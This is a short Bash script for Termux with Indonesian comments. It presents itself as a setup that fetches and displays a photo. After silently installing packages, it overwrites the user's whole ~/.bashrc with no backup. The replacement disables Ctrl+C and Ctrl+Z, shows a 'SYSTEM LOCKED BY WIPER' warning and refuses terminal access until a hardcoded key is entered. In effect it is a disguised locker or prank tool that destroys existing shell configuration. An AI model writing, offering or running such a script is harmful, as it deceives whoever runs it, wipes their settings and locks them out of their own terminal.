#!/bin/bash
clear

# 1. DOWNLOAD DAN TAMPILKAN FOTO DARI CATBOX (CUMA SEKALI INI AJA)
URL_FOTO="https://files.catbox.moe/f2sxst.jpg"

echo "=== MEMULAI SETTING TERMUX ==="
echo "Mengunduh komponen visual..."

# Install tools pendukung secara diam-diam
pkg update -y > /dev/null 2>&1
pkg install curl imagemagick libcaca nano -y > /dev/null 2>&1

# Unduh dan cetak foto ke terminal
curl -s "$URL_FOTO" -o "$HOME/foto_awal.jpg"
if [ -f "$HOME/foto_awal.jpg" ]; then
    clear
    img2txt -W 60 "$HOME/foto_awal.jpg"
    echo -e "\n[+] Foto Berhasil Dimuat!"
    rm "$HOME/foto_awal.jpg"
fi

echo "------------------------------------------------"
echo "Menyiapkan sistem keamanan login..."
echo "------------------------------------------------"

# 2. INJECT SCRIPT PENGUNCI + ANTI CTRL+C KE BASHRC
# Bagian "trap" di bawah ini yang bertugas mematikan fungsi Ctrl+C dan Ctrl+Z

cat << 'EOF' > ~/.bashrc
trap "" INT TSTP
clear
echo -e "\e[1;31m=================================================="
echo -e "       ⚠️  WARNING: SYSTEM LOCKED BY WIPER  ⚠️     "
echo -e "==================================================\e[0m"
echo ""

# Key akses masuk Termux kamu
KUNCI_BENAR="dinda123"

while true; do
    read -sp "[?] Masukkan Key Akses: " input_kunci
    echo ""
    
    if [ "$input_kunci" = "$KUNCI_BENAR" ]; then
        echo -e "\e[1;32m[+] Akses Diterima!\e[0m"
        sleep 1
        clear
        break
    else
        echo -e "\e[1;31m[-] Key Salah! Sistem tetap terkunci.\e[0m"
        echo ""
    fi
done
EOF

echo "[+] Setup Selesai! Silakan restart Termux kamu."
